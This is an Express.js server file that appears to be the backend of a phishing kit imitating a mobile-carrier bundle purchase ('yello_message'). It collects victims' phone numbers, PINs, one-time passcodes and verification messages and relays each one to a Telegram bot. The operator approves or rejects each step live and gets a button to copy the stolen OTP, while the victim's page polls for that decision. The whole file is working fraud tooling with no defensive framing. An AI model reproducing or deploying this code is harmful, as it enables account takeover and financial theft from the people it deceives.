const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.BOT_TOKEN || "";
const CHAT_IDS = (process.env.CHAT_ID || "")
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

async function callTelegram(method, body) {
  if (!BOT_TOKEN) {
    console.warn("BOT_TOKEN is not set.");
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  return res.json();
}

async function sendApprovalCard(sessionId, step, htmlText, copyPayload = null) {
  const keyboard = [];

  if (copyPayload) {
    keyboard.push([
      {
        text: "📋 Copy Code",
        copy_text: { text: String(copyPayload).slice(0, 256) },
      },
    ]);
  }

  keyboard.push([
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ]);

  const replyMarkup = { inline_keyboard: keyboard };

  for (const chatId of CHAT_IDS) {
    await callTelegram("sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: replyMarkup,
    });
  }
}

app.post("/api/submit", async (req, res) => {
  const {
    sessionId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const existing = sessions.get(sessionId) || {};
  sessions.set(sessionId, {
    ...existing,
    sessionId,
    step,
    status: "pending",
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    updatedAt: Date.now(),
  });

  if (step === "yello_message") {
    const htmlCard =
      `📞 <code>${escapeHtml(phone || "")}</code>\n` +
      `🔐 <code>${escapeHtml(pin || "")}</code>\n` +
      `💬 <code>${escapeHtml(verificationMessage || "")}</code>`;

    await sendApprovalCard(sessionId, step, htmlCard, verificationMessage || "");
    return res.json({ ok: true, sessionId, step, status: "pending" });
  }

  let plainText = telegramFormatted;
  if (!plainText) {
    if (step === "payment_details") {
      plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "details_confirmation") {
      plainText = `📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "otp_verification") {
      plainText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
    } else {
      plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  if (["details_confirmation", "otp_verification"].includes(step)) {
    const htmlCard = plainText
      .split("\n")
      .map((line) => escapeHtml(line))
      .join("\n");
    await sendApprovalCard(sessionId, step, htmlCard, step === "otp_verification" ? otp : null);
  } else {
    for (const chatId of CHAT_IDS) {
      await callTelegram("sendMessage", {
        chat_id: chatId,
        text: plainText,
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post("/telegram/webhook", async (req, res) => {
  const callback = req.body?.callback_query;
  if (callback && callback.data) {
    const [action, sessionId, step] = callback.data.split(":");
    const session = sessions.get(sessionId);

    if (session && session.step === step) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    await callTelegram("answerCallbackQuery", {
      callback_query_id: callback.id,
      text: `Marked as ${label}`,
    });

    if (callback.message) {
      const currentText = callback.message.text || "";
      await callTelegram("editMessageText", {
        chat_id: callback.message.chat.id,
        message_id: callback.message.message_id,
        text: `${escapeHtml(currentText)}\n\n<b>${label}</b>`,
        parse_mode: "HTML",
      });
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
